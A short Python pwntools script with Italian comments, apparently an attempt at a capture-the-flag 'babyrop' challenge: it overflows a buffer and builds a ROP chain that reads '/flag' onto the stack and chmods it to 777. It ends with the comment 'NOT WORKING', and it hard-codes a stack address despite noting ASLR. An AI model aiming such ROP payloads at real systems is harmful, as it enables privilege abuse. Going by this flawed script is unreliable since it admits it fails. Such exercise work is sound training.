#ASLR -> INDIRIZZO STACK NON CONOSCIUTO
#USO GADGET -> per evitare che la rop chain venga interpretata come il ret addr
#  -> shifto lo stack

from pwn import *
context.arch = 'amd64'
elf = ELF("/challenge/babyrop_level4.1")
io = elf.process()

#leak traccia
input_buff = 0x7ffc9190b8c0

buff_addr = 0x58

#costruisco rop chain usando l'indirizzo assoluto come destinazione
rop = ROP(elf)
rop.read(0, input_buff, 6) # Leggi 6 byte da stdin e scrivili nell'input_buff
rop.chmod(input_buff, 0o777) # Cambia i permessi del file all'indirizzo input_buff

PAYLOAD = b'A' * buff_addr + rop.chain() 


io.send(PAYLOAD)
io.send(b"/flag\x00")

io.interactive()

#NOT WORKING